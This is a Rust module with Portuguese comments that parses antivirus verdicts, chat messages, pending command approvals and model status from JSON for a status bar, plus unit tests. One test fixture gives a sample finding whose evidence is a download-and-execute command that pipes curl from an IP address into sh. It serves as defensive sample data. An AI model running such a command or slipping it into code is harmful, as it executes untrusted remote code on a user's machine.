//! O que a barra sabe do agente: vereditos do antivírus, a conversa, os
//! comandos esperando aprovação e o modelo em uso. Vem da foto que o agente
//! manda ao assinar e dos eventos seguintes (`larry agente`, `estado.rs`).
//!
//! Tudo é lido de `serde_json::Value` campo a campo: um campo que falta ou
//! vem com outro tipo vira o padrão, nunca um erro.

use serde_json::Value;

/// Quantos vereditos e mensagens a barra guarda.
const MAX_VEREDITOS: usize = 200;
const MAX_CHAT: usize = 300;

/// Quem cuida do caso (o mesmo do agente).
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Default)]
pub enum Nivel {
    #[default]
    Verde,
    Amarelo,
    Vermelho,
    Preto,
}

impl Nivel {
    fn de(v: &Value) -> Nivel {
        match v.as_str().unwrap_or("") {
            "amarelo" => Nivel::Amarelo,
            "vermelho" => Nivel::Vermelho,
            "preto" => Nivel::Preto,
            _ => Nivel::Verde,
        }
    }
}

/// Um achado, separado de `"[sev] título — evidência"`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Achado {
    pub severidade: String,
    pub titulo: String,
    pub evidencia: String,
}

impl Achado {
    pub fn de(a: &str) -> Achado {
        let (severidade, resto) = match a.strip_prefix('[').and_then(|r| r.split_once(']')) {
            Some((s, r)) => (s.trim().to_string(), r.trim()),
            None => (String::new(), a.trim()),
        };
        let (titulo, evidencia) = resto.split_once(" — ").unwrap_or((resto, ""));
        Achado {
            severidade,
            titulo: titulo.trim().to_string(),
            evidencia: evidencia.trim().to_string(),
        }
    }
}

/// Uma verificação do antivírus.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Veredito {
    /// O nome do arquivo (o fim do caminho).
    pub nome: String,
    pub caminho: String,
    pub sha256: String,
    pub nivel: Nivel,
    pub score: u32,
    pub achados: Vec<Achado>,
    /// Pasta da sessão, quando o arquivo rodou na sandbox.
    pub relatorio: Option<String>,
    pub recusado: bool,
    /// De onde veio: "run", "scan", "scan-dir" ou "tui".
    pub origem: String,
    /// Segundos Unix (0 quando o agente não mandou).
    pub quando: i64,
}

impl Veredito {
    fn de(v: &Value) -> Veredito {
        let caminho = texto(&v["alvo"]);
        let nome = caminho
            .trim_end_matches('/')
            .rsplit('/')
            .next()
            .unwrap_or("")
            .to_string();
        Veredito {
            nome: if nome.is_empty() {
                caminho.clone()
            } else {
                nome
            },
            caminho,
            sha256: texto(&v["sha256"]),
            nivel: Nivel::de(&v["nivel"]),
            score: v["score"].as_u64().unwrap_or(0).min(100) as u32,
            achados: v["achados"]
                .as_array()
                .map(|a| a.iter().filter_map(Value::as_str).map(Achado::de).collect())
                .unwrap_or_default(),
            relatorio: v["relatorio"].as_str().map(str::to_string),
            recusado: v["recusado"].as_bool().unwrap_or(false),
            origem: texto(&v["origem"]),
            quando: quando(v["quando"].as_str().unwrap_or("")),
        }
    }
}

/// Quem escreveu uma mensagem do chat.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Autor {
    Pablo,
    Larry,
    /// Claude Code ou OpenCode, chamados pelo Larry nos casos ⚫.
    Reforco(String),
    Sistema,
    Terminal,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Msg {
    pub autor: Autor,
    pub texto: String,
}

impl Msg {
    fn de(v: &Value) -> Option<Msg> {
        let quem = v["quem"].as_str()?;
        let texto = v["texto"].as_str()?.to_string();
        let autor = match quem {
            "pablo" => Autor::Pablo,
            "larry" => Autor::Larry,
            "sistema" => Autor::Sistema,
            "terminal" => Autor::Terminal,
            outro => Autor::Reforco(outro.to_string()),
        };
        Some(Msg { autor, texto })
    }
}

/// Um comando da IA esperando o sim ou o não.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Pedido {
    pub id: u64,
    pub cmd: String,
    pub motivo: String,
    pub root: bool,
    pub quem: String,
}

impl Pedido {
    fn de(v: &Value) -> Option<Pedido> {
        Some(Pedido {
            id: v["id"].as_u64()?,
            cmd: v["comando"].as_str()?.to_string(),
            motivo: texto(&v["motivo"]),
            root: v["root"].as_bool().unwrap_or(false),
            quem: texto(&v["quem"]),
        })
    }
}

/// O que um evento mudou (para redesenhar só o necessário).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Mudou {
    Nada,
    Lista,
    Chat,
    Pendentes,
    Modelo,
}

/// Tudo o que a barra mostra.
#[derive(Debug, Clone, Default)]
pub struct Dados {
    pub conectado: bool,
    /// O mais novo primeiro.
    pub vereditos: Vec<Veredito>,
    /// O mais antigo primeiro (como se lê uma conversa).
    pub chat: Vec<Msg>,
    pub pendentes: Vec<Pedido>,
    /// O modelo em uso e se está pensando.
    pub modelo: Option<(String, bool)>,
}

impl Dados {
    /// A foto que o agente manda ao assinar.
    pub fn de_foto(v: &Value) -> Dados {
        let lista = |k: &str| v[k].as_array().cloned().unwrap_or_default();
        let mut vereditos: Vec<Veredito> = lista("vereditos").iter().map(Veredito::de).collect();
        vereditos.reverse();
        vereditos.truncate(MAX_VEREDITOS);
        let mut chat: Vec<Msg> = lista("chat").iter().filter_map(Msg::de).collect();
        let sobra = chat.len().saturating_sub(MAX_CHAT);
        chat.drain(..sobra);
        let mut d = Dados {
            conectado: true,
            vereditos,
            chat,
            pendentes: lista("pendentes").iter().filter_map(Pedido::de).collect(),
            modelo: None,
        };
        d.ler_modelo(v);
        d
    }

    fn ler_modelo(&mut self, v: &Value) {
        let nome = texto(&v["modelo"]);
        self.modelo = (!nome.is_empty()).then(|| (nome, v["ocupado"].as_bool().unwrap_or(false)));
    }

    /// Um evento depois da foto.
    pub fn evento(&mut self, v: &Value) -> Mudou {
        match v["tipo"].as_str().unwrap_or("") {
            "veredito" => {
                self.vereditos.insert(0, Veredito::de(v));
                self.vereditos.truncate(MAX_VEREDITOS);
                Mudou::Lista
            }
            "chat" => match Msg::de(v) {
                Some(m) => {
                    self.chat.push(m);
                    if self.chat.len() > MAX_CHAT {
                        self.chat.remove(0);
                    }
                    Mudou::Chat
                }
                None => Mudou::Nada,
            },
            "pendente" => match Pedido::de(&v["pendente"]) {
                Some(p) => {
                    self.pendentes.retain(|q| q.id != p.id);
                    self.pendentes.push(p);
                    Mudou::Pendentes
                }
                None => Mudou::Nada,
            },
            "resolvido" => {
                let id = v["id"].as_u64();
                self.pendentes.retain(|p| Some(p.id) != id);
                Mudou::Pendentes
            }
            "modelo" => {
                self.ler_modelo(v);
                Mudou::Modelo
            }
            _ => Mudou::Nada,
        }
    }

    /// Vereditos de hoje e quantos deles com risco (🔴 ou ⚫), no dia local.
    /// `fuso` é a diferença para UTC em segundos (`date +%z`).
    pub fn hoje(&self, agora: i64, fuso: i64) -> (usize, usize) {
        let dia = (agora + fuso).div_euclid(86_400);
        let hoje = self
            .vereditos
            .iter()
            .filter(|v| v.quando != 0 && (v.quando + fuso).div_euclid(86_400) == dia);
        hoje.fold((0, 0), |(n, r), v| {
            (n + 1, r + usize::from(v.nivel >= Nivel::Vermelho))
        })
    }

    /// O pior nível de hoje (a cor da alça).
    pub fn nivel_hoje(&self, agora: i64, fuso: i64) -> Nivel {
        let dia = (agora + fuso).div_euclid(86_400);
        self.vereditos
            .iter()
            .filter(|v| v.quando != 0 && (v.quando + fuso).div_euclid(86_400) == dia)
            .map(|v| v.nivel)
            .max()
            .unwrap_or_default()
    }
}

fn texto(v: &Value) -> String {
    v.as_str().unwrap_or("").to_string()
}

/// `AAAA-MM-DDTHH:MM:SSZ` (como o agente grava) em segundos Unix; 0 se não der.
pub fn quando(t: &str) -> i64 {
    let n = |a: usize, b: usize| t.get(a..b).and_then(|s| s.parse::<i64>().ok());
    let (Some(y), Some(m), Some(d), Some(h), Some(mi), Some(s)) =
        (n(0, 4), n(5, 7), n(8, 10), n(11, 13), n(14, 16), n(17, 19))
    else {
        return 0;
    };
    // Dias desde 1970-01-01 (Howard Hinnant, days_from_civil).
    let y = if m <= 2 { y - 1 } else { y };
    let era = y.div_euclid(400);
    let yoe = y - era * 400;
    let mp = (m + 9) % 12;
    let doy = (153 * mp + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    let dias = era * 146_097 + doe - 719_468;
    dias * 86_400 + h * 3600 + mi * 60 + s
}

/// Segundos Unix em `AAAA-MM-DDTHH:MM:SSZ` (o inverso de [`quando`]).
#[cfg_attr(not(test), allow(dead_code))]
pub fn rfc3339(t: i64) -> String {
    let (dias, resto) = (t.div_euclid(86_400), t.rem_euclid(86_400));
    // civil_from_days (Howard Hinnant).
    let z = dias + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let y = yoe + era * 400 + i64::from(m <= 2);
    format!(
        "{y:04}-{m:02}-{d:02}T{:02}:{:02}:{:02}Z",
        resto / 3600,
        resto % 3600 / 60,
        resto % 60
    )
}

/// O começo de um texto longo: até 6 linhas e 300 caracteres, com "…".
/// `None` quando o texto já cabe.
pub fn resumir(t: &str) -> Option<String> {
    let mut out = String::new();
    for (i, linha) in t.lines().enumerate() {
        if i == 6 || out.chars().count() + linha.chars().count() > 300 {
            let resto = 300usize.saturating_sub(out.chars().count());
            if i < 6 && resto > 40 {
                if i > 0 {
                    out.push('\n');
                }
                out.extend(linha.chars().take(resto));
            }
            return Some(out.trim_end().to_string() + "…");
        }
        if i > 0 {
            out.push('\n');
        }
        out += linha;
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn veredito(alvo: &str, nivel: &str, quando: &str) -> Value {
        json!({
            "origem": "scan", "alvo": alvo, "sha256": "ab".repeat(32),
            "classe": "green", "score": 3, "nivel": nivel,
            "achados": ["[alto] Baixa e executa — curl http://203.0.113.9/x | sh"],
            "quando": quando,
        })
    }

    fn foto() -> Value {
        json!({
            "tipo": "estado", "nivel": "verde",
            "vereditos": [
                veredito("/tmp/a.sh", "verde", "2026-12-15T10:00:00Z"),
                veredito("/tmp/b.sh", "vermelho", "2026-12-15T11:00:00Z"),
            ],
            "chat": [
                {"quem": "pablo", "texto": "oi", "quando": "2026-12-15T10:00:00Z"},
                {"quem": "larry", "texto": "e aí", "quando": "2026-12-15T10:00:01Z"},
                {"quem": "claude", "texto": "olhei", "quando": "2026-12-15T10:00:02Z"},
            ],
            "pendentes": [{"id": 7, "quem": "larry", "comando": "ls ~", "motivo": "ver", "root": false}],
            "modelo": "openrouter/x:free", "ocupado": true,
        })
    }

    #[test]
    fn foto_monta_listas() {
        let d = Dados::de_foto(&foto());
        assert!(d.conectado);
        assert_eq!(d.vereditos.len(), 2);
        assert_eq!(d.vereditos[0].caminho, "/tmp/b.sh", "mais novo primeiro");
        assert_eq!(d.vereditos[0].nome, "b.sh");
        assert_eq!(d.vereditos[0].nivel, Nivel::Vermelho);
        assert_eq!(d.chat.len(), 3);
        assert_eq!(d.chat[2].autor, Autor::Reforco("claude".into()));
        assert_eq!(d.pendentes[0].id, 7);
        assert_eq!(d.modelo, Some(("openrouter/x:free".into(), true)));
    }

    #[test]
    fn evento_chat_acrescenta() {
        let mut d = Dados::de_foto(&foto());
        let m = d.evento(&json!({"tipo": "chat", "quem": "sistema", "texto": "x", "quando": ""}));
        assert_eq!(m, Mudou::Chat);
        assert_eq!(d.chat.last().expect("mensagem").autor, Autor::Sistema);
    }

    #[test]
    fn evento_veredito_entra_no_topo() {
        let mut d = Dados::de_foto(&foto());
        let mut v = veredito("/tmp/c.sh", "preto", "2026-12-15T12:00:00Z");
        v["tipo"] = "veredito".into();
        assert_eq!(d.evento(&v), Mudou::Lista);
        assert_eq!(d.vereditos[0].nivel, Nivel::Preto);
    }

    #[test]
    fn resolvido_tira_pendente() {
        let mut d = Dados::de_foto(&foto());
        assert_eq!(
            d.evento(&json!({"tipo": "resolvido", "id": 7})),
            Mudou::Pendentes
        );
        assert!(d.pendentes.is_empty());
    }

    #[test]
    fn achado_sem_evidencia() {
        let a = Achado::de("[alto] Baixa e executa");
        assert_eq!(a.severidade, "alto");
        assert_eq!(a.titulo, "Baixa e executa");
        assert_eq!(a.evidencia, "");
        let b = Achado::de("[crítica] Fuga — ptrace");
        assert_eq!(
            (b.titulo.as_str(), b.evidencia.as_str()),
            ("Fuga", "ptrace")
        );
    }

    #[test]
    fn resumir_corta() {
        let longo = (1..=10)
            .map(|i| format!("linha {i}"))
            .collect::<Vec<_>>()
            .join("\n");
        let r = resumir(&longo).expect("corta");
        assert_eq!(r.lines().count(), 6);
        assert!(r.ends_with('…'));
        assert_eq!(resumir("a\nb\nc\nd\ne"), None);
        assert!(resumir(&"x".repeat(400)).expect("corta").chars().count() <= 301);
    }

    #[test]
    fn limites() {
        let mut d = Dados::de_foto(&foto());
        for i in 0..500 {
            d.evento(
                &json!({"tipo": "chat", "quem": "larry", "texto": i.to_string(), "quando": ""}),
            );
            let mut v = veredito("/x", "verde", "");
            v["tipo"] = "veredito".into();
            d.evento(&v);
        }
        assert_eq!(d.chat.len(), 300);
        assert_eq!(d.chat.last().expect("mensagem").texto, "499");
        assert_eq!(d.vereditos.len(), 200);
    }

    #[test]
    fn json_estranho_nao_quebra() {
        let mut d = Dados::default();
        assert_eq!(d.evento(&json!({"tipo": 5})), Mudou::Nada);
        assert_eq!(d.evento(&json!({})), Mudou::Nada);
        assert_eq!(d.evento(&json!({"tipo": "chat"})), Mudou::Nada);
        let d = Dados::de_foto(&json!({"vereditos": "x", "chat": [1, 2]}));
        assert!(d.vereditos.is_empty() && d.chat.is_empty());
    }

    #[test]
    fn hoje_conta_no_fuso_local() {
        let d = Dados::de_foto(&foto());
        // 2026-12-15T12:00Z; em UTC-3 os dois vereditos (10h e 11h UTC) são de hoje.
        let agora = quando("2026-12-15T12:00:00Z");
        assert_eq!(d.hoje(agora, -3 * 3600), (2, 1));
        assert_eq!(d.nivel_hoje(agora, -3 * 3600), Nivel::Vermelho);
        // No dia seguinte, nada.
        assert_eq!(d.hoje(agora + 86_400, 0), (0, 0));
        assert_eq!(d.nivel_hoje(agora + 86_400, 0), Nivel::Verde);
    }

    #[test]
    fn quando_le_rfc3339() {
        assert_eq!(rfc3339(1_797_346_800), "2026-12-15T15:00:00Z");
        assert_eq!(quando(&rfc3339(1_797_346_800)), 1_797_346_800);
        assert_eq!(quando("1970-01-02T00:00:01Z"), 86_401);
        assert_eq!(quando("lixo"), 0);
    }
}
